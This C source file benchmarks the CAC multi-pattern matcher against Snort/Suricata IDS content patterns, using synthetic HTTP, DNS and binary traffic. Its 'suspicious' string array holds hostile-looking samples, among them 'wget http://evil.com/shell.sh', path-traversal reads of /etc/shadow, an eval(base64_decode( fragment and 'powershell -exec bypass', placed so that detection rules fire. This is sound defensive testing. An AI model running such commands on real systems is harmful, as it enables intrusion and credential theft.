/*
 * test_snort.c — Real-world benchmark: CAC vs Snort/Suricata content patterns
 *
 * Loads 63K+ real IDS content patterns from Emerging Threats ruleset,
 * generates realistic network traffic, and benchmarks CAC construction
 * and search performance at various pattern-set sizes.
 */
#define _POSIX_C_SOURCE 199309L
#include <ctype.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <time.h>

#include "cac.h"

/* ── Timing ────────────────────────────────────────────────────── */

static double time_sec(void) {
  struct timespec ts;
  clock_gettime(CLOCK_MONOTONIC, &ts);
  return (double)ts.tv_sec + (double)ts.tv_nsec * 1e-9;
}

/* ── Hex decoding ──────────────────────────────────────────────── */

static int hex_val(char c) {
  if (c >= '0' && c <= '9')
    return c - '0';
  if (c >= 'a' && c <= 'f')
    return c - 'a' + 10;
  if (c >= 'A' && c <= 'F')
    return c - 'A' + 10;
  return -1;
}

/* Decode a hex-encoded line into bytes. Returns length. */
static int hex_decode(const char *hex, uint8_t *out, int max_len) {
  int len = 0;
  while (*hex && *(hex + 1) && len < max_len) {
    int hi = hex_val(*hex);
    int lo = hex_val(*(hex + 1));
    if (hi < 0 || lo < 0)
      break;
    out[len++] = (uint8_t)((hi << 4) | lo);
    hex += 2;
  }
  return len;
}

/* ── Pattern loading ──────────────────────────────────────────── */

typedef struct {
  uint8_t *data;
  int len;
} pattern_t;

typedef struct {
  pattern_t *patterns;
  int count;
  int capacity;
} pattern_set_t;

static void pattern_set_init(pattern_set_t *ps) {
  ps->count = 0;
  ps->capacity = 8192;
  ps->patterns = (pattern_t *)malloc((size_t)ps->capacity * sizeof(pattern_t));
}

static void pattern_set_add(pattern_set_t *ps, const uint8_t *data, int len) {
  if (ps->count >= ps->capacity) {
    ps->capacity *= 2;
    ps->patterns = (pattern_t *)realloc(ps->patterns, (size_t)ps->capacity *
                                                          sizeof(pattern_t));
  }
  ps->patterns[ps->count].data = (uint8_t *)malloc((size_t)len);
  memcpy(ps->patterns[ps->count].data, data, (size_t)len);
  ps->patterns[ps->count].len = len;
  ps->count++;
}

static void pattern_set_destroy(pattern_set_t *ps) {
  for (int i = 0; i < ps->count; i++)
    free(ps->patterns[i].data);
  free(ps->patterns);
}

static int load_patterns(const char *filename, pattern_set_t *ps) {
  FILE *f = fopen(filename, "r");
  if (!f) {
    /* Try relative to executable directory */
    char alt[512];
    snprintf(alt, sizeof(alt), "data/snort_patterns.txt");
    f = fopen(alt, "r");
    if (!f) {
      fprintf(stderr, "Cannot open %s or %s\n", filename, alt);
      return -1;
    }
  }

  char line[4096];
  uint8_t decoded[2048];
  pattern_set_init(ps);

  while (fgets(line, sizeof(line), f)) {
    /* Strip newline */
    int slen = (int)strlen(line);
    while (slen > 0 && (line[slen - 1] == '\n' || line[slen - 1] == '\r'))
      line[--slen] = '\0';
    if (slen == 0)
      continue;

    int dlen = hex_decode(line, decoded, (int)sizeof(decoded));
    if (dlen >= 3) {
      pattern_set_add(ps, decoded, dlen);
    }
  }

  fclose(f);
  return ps->count;
}

/* ── Traffic generation ───────────────────────────────────────── */

/*
 * Generate realistic network-like traffic: mix of HTTP headers,
 * DNS queries, TLS handshakes, and random binary.
 */
static char *generate_network_traffic(size_t *out_len, size_t target_mb) {
  size_t buf_size = target_mb * 1024 * 1024;
  char *buf = (char *)malloc(buf_size);
  if (!buf)
    return NULL;

  size_t offset = 0;
  unsigned seed = 0xDEADBEEF;

  const char *http_templates[] = {
      "GET /api/v2/users/profile HTTP/1.1\r\nHost: api.example.com\r\n"
      "User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64)\r\n"
      "Accept: application/json\r\nConnection: keep-alive\r\n\r\n",

      "POST /login HTTP/1.1\r\nHost: auth.service.internal\r\n"
      "Content-Type: application/x-www-form-urlencoded\r\n"
      "Content-Length: 42\r\n\r\nusername=admin&password=hunter2&remember=1",

      "HTTP/1.1 200 OK\r\nContent-Type: text/html; charset=utf-8\r\n"
      "Server: nginx/1.24.0\r\nX-Request-ID: a1b2c3d4\r\n"
      "Set-Cookie: session=abc123; HttpOnly; Secure\r\n\r\n"
      "<html><head><title>Dashboard</title></head><body>OK</body></html>\n",

      "GET /downloads/update.exe HTTP/1.1\r\nHost: cdn.example.com\r\n"
      "Accept: */*\r\nRange: bytes=0-1023\r\n\r\n",

      "HTTP/1.1 404 Not Found\r\nServer: Apache/2.4.52\r\n"
      "Content-Type: text/html\r\n\r\n<html><body>Not Found</body></html>\n",
  };

  const char *dns_templates[] = {
      "\x12\x34\x01\x00\x00\x01\x00\x00\x00\x00\x00\x00"
      "\x03www\x06google\x03com\x00\x00\x01\x00\x01",
      "\x56\x78\x01\x00\x00\x01\x00\x00\x00\x00\x00\x00"
      "\x04mail\x07example\x03com\x00\x00\x0f\x00\x01",
      "\xab\xcd\x81\x80\x00\x01\x00\x01\x00\x00\x00\x00"
      "\x03api\x06github\x03com\x00\x00\x01\x00\x01",
  };

  /* Some "suspicious" content that Snort rules might match */
  const char *suspicious[] = {
      "/etc/passwd",
      "/bin/sh",
      "cmd.exe",
      "SELECT * FROM users WHERE",
      "<script>alert(1)</script>",
      "../../../../../../etc/shadow",
      "eval(base64_decode(",
      "powershell -exec bypass",
      "wget http://evil.com/shell.sh",
      "User-Agent: Nmap",
  };

  int n_http = (int)(sizeof(http_templates) / sizeof(http_templates[0]));
  int n_dns = (int)(sizeof(dns_templates) / sizeof(dns_templates[0]));
  int n_susp = (int)(sizeof(suspicious) / sizeof(suspicious[0]));

  while (offset < buf_size - 1024) {
    seed = seed * 1103515245 + 12345;
    int choice = (int)((seed >> 16) % 100);

    if (choice < 50) {
      /* HTTP traffic (50%) */
      int idx = (int)((seed >> 8) % (unsigned)n_http);
      size_t tlen = strlen(http_templates[idx]);
      if (offset + tlen < buf_size) {
        memcpy(buf + offset, http_templates[idx], tlen);
        offset += tlen;
      }
    } else if (choice < 65) {
      /* DNS-like traffic (15%) */
      int idx = (int)((seed >> 8) % (unsigned)n_dns);
      /* DNS templates have embedded nulls, use fixed sizes */
      size_t tlen = 32;
      if (offset + tlen < buf_size) {
        memcpy(buf + offset, dns_templates[idx], tlen);
        offset += tlen;
      }
    } else if (choice < 75) {
      /* Suspicious content (10%) — to trigger some matches */
      int idx = (int)((seed >> 8) % (unsigned)n_susp);
      size_t tlen = strlen(suspicious[idx]);
      if (offset + tlen + 1 < buf_size) {
        memcpy(buf + offset, suspicious[idx], tlen);
        buf[offset + tlen] = '\n';
        offset += tlen + 1;
      }
    } else {
      /* Random binary (25%) — simulates encrypted/binary traffic */
      int blen = 64 + (int)((seed >> 12) % 256);
      if (offset + (size_t)blen < buf_size) {
        for (int i = 0; i < blen; i++) {
          seed = seed * 1103515245 + 12345;
          buf[offset++] = (char)(seed >> 16);
        }
      }
    }
  }

  *out_len = offset;
  return buf;
}

/* ── Benchmark ────────────────────────────────────────────────── */

static void run_benchmark(pattern_set_t *all_pats, const char *data,
                          size_t data_len, int n_pats, int k) {
  /* Build */
  double t0 = time_sec();
  cac_t *cac = cac_create();
  if (!cac) {
    printf(
        "│ %7dK  │  OOM cac_create      │          │          │          │\n",
        n_pats / 1000);
    fflush(stdout);
    return;
  }

  for (int i = 0; i < n_pats && i < all_pats->count; i++) {
    if (!cac_add_pattern(cac, (const char *)all_pats->patterns[i].data,
                         all_pats->patterns[i].len, i)) {
      printf(
          "│ %7dK  │  OOM add pat %d      │          │          │          │\n",
          n_pats / 1000, i);
      fflush(stdout);
      cac_destroy(cac);
      return;
    }
  }

  if (!cac_compile(cac, data, data_len, k)) {
    printf(
        "│ %7dK  │  OOM compile         │          │          │          │\n",
        n_pats / 1000);
    fflush(stdout);
    cac_destroy(cac);
    return;
  }
  double t1 = time_sec();
  double build_ms = (t1 - t0) * 1000.0;

  /* Search — multiple iterations for small sets */
  int iters = (n_pats <= 10000) ? 5 : (n_pats <= 50000) ? 3 : 1;
  int total_matches = 0;

  double ts0 = time_sec();
  for (int it = 0; it < iters; it++) {
    total_matches = cac_search(cac, data, data_len, NULL, NULL);
  }
  double ts1 = time_sec();

  double throughput = ((double)data_len * iters / 1048576.0) / (ts1 - ts0);
  size_t mem = cac_memory_usage(cac);
  int states = cac_state_count(cac);
  double coverage = cac_coverage(cac) * 100.0;

  if (n_pats >= 10000) {
    printf("│ %6.1fK   │ %7.0f   │ %8.1f MB/s │ %6.1f MB │ %8d  │  %5.1f%%  │ "
           "%6d │\n",
           (double)n_pats / 1000.0, build_ms, throughput,
           (double)mem / 1048576.0, states, coverage, total_matches);
  } else {
    printf("│ %6dK   │ %7.0f   │ %8.1f MB/s │ %6.1f MB │ %8d  │  %5.1f%%  │ "
           "%6d │\n",
           n_pats / 1000, build_ms, throughput, (double)mem / 1048576.0, states,
           coverage, total_matches);
  }
  fflush(stdout);

  cac_destroy(cac);
}

/* ── Main ─────────────────────────────────────────────────────── */

int main(int argc, char **argv) {
  const char *pat_file = (argc > 1) ? argv[1] : "data/snort_patterns.txt";

  printf("\n");
  printf(
      "╔═══════════════════════════════════════════════════════════════════════"
      "══════════════╗\n");
  printf(
      "║   CAC Real-World Benchmark — Snort/Suricata IDS Patterns (ET Open)  "
      "               ║\n");
  printf(
      "╚═══════════════════════════════════════════════════════════════════════"
      "══════════════╝\n\n");

  /* Load patterns */
  printf("Loading patterns from %s...\n", pat_file);
  pattern_set_t pats;
  int n_loaded = load_patterns(pat_file, &pats);
  if (n_loaded <= 0) {
    fprintf(stderr, "Failed to load patterns\n");
    return 1;
  }
  printf("  Loaded: %d unique IDS content patterns\n", n_loaded);

  /* Pattern length stats */
  int min_len = 99999, max_len = 0;
  long total_len = 0;
  int printable = 0;
  for (int i = 0; i < pats.count; i++) {
    if (pats.patterns[i].len < min_len)
      min_len = pats.patterns[i].len;
    if (pats.patterns[i].len > max_len)
      max_len = pats.patterns[i].len;
    total_len += pats.patterns[i].len;
    int is_print = 1;
    for (int j = 0; j < pats.patterns[i].len && is_print; j++)
      if (!isprint(pats.patterns[i].data[j]) &&
          !isspace(pats.patterns[i].data[j]))
        is_print = 0;
    if (is_print)
      printable++;
  }
  printf("  Length range: %d – %d bytes (avg: %.1f)\n", min_len, max_len,
         (double)total_len / pats.count);
  printf("  Printable-only: %d (%.1f%%)   Binary: %d (%.1f%%)\n\n", printable,
         100.0 * printable / pats.count, pats.count - printable,
         100.0 * (pats.count - printable) / pats.count);

  /* Generate network traffic */
  size_t data_len;
  printf("Generating 8 MB realistic network traffic...\n");
  char *data = generate_network_traffic(&data_len, 8);
  if (!data) {
    fprintf(stderr, "OOM generating traffic\n");
    pattern_set_destroy(&pats);
    return 1;
  }
  printf("  Generated: %.2f MB\n\n", (double)data_len / 1048576.0);

  /* Run benchmarks at increasing pattern counts */
  int k = 64;
  printf("Alphabet size: k=%d\n\n", k);

  printf("┌───────────┬───────────┬──────────────┬──────────┬───────────┬──────"
         "────┬────────┐\n");
  printf("│ Patterns  │ Build(ms) │ Throughput   │ Memory   │ States    │ "
         "Coverage │ Matches│\n");
  printf("├───────────┼───────────┼──────────────┼──────────┼───────────┼──────"
         "────┼────────┤\n");
  fflush(stdout);

  int steps[] = {1000, 2000, 5000, 10000, 20000, 30000, 40000, 50000, 63118};
  int n_steps = (int)(sizeof(steps) / sizeof(steps[0]));

  for (int si = 0; si < n_steps; si++) {
    int n = steps[si];
    if (n > pats.count)
      n = pats.count;
    run_benchmark(&pats, data, data_len, n, k);
    if (n >= pats.count)
      break;
  }

  printf("└───────────┴───────────┴──────────────┴──────────┴───────────┴──────"
         "────┴────────┘\n");

  /* Compare k values on full set — including auto-select */
  printf("\n── Alphabet Size Comparison (all %d patterns) ──\n\n", pats.count);
  printf("┌──────────┬───────────┬──────────────┬──────────┬──────────┬────────"
         "┐\n");
  printf("│  k       │ Build(ms) │ Throughput   │ Memory   │ Coverage │ "
         "Matches│\n");
  printf("├──────────┼───────────┼──────────────┼──────────┼──────────┼────────"
         "┤\n");
  fflush(stdout);

  int k_values[] = {0, 32, 48, 64, 96, 128};
  for (int ki = 0; ki < (int)(sizeof(k_values) / sizeof(k_values[0])); ki++) {
    int kv = k_values[ki];

    double t0 = time_sec();
    cac_t *cac = cac_create();
    if (!cac)
      continue;

    for (int i = 0; i < pats.count; i++) {
      cac_add_pattern(cac, (const char *)pats.patterns[i].data,
                      pats.patterns[i].len, i);
    }
    cac_compile(cac, data, data_len, kv);
    double t1 = time_sec();

    int matches = cac_search(cac, data, data_len, NULL, NULL);
    double ts0 = time_sec();
    cac_search(cac, data, data_len, NULL, NULL);
    double ts1 = time_sec();

    double build_ms = (t1 - t0) * 1000.0;
    double throughput = ((double)data_len / 1048576.0) / (ts1 - ts0);
    size_t mem = cac_memory_usage(cac);
    int actual_k = cac_alphabet_size(cac);

    if (kv == 0) {
      printf(
          "│ auto=%3d │ %7.0f   │ %8.1f MB/s │ %5.0f MB │  %5.1f%%  │ %6d │\n",
          actual_k, build_ms, throughput, (double)mem / 1048576.0,
          cac_coverage(cac) * 100.0, matches);
    } else {
      printf("│ %8d │ %7.0f   │ %8.1f MB/s │ %5.0f MB │  %5.1f%%  │ %6d │\n",
             kv, build_ms, throughput, (double)mem / 1048576.0,
             cac_coverage(cac) * 100.0, matches);
    }
    fflush(stdout);

    cac_destroy(cac);
  }

  printf("└──────────┴───────────┴──────────────┴──────────┴──────────┴────────"
         "┘\n");

  /* Cleanup */
  free(data);
  pattern_set_destroy(&pats);

  printf("\n✓ Real-world Snort/Suricata benchmark complete\n\n");
  return 0;
}
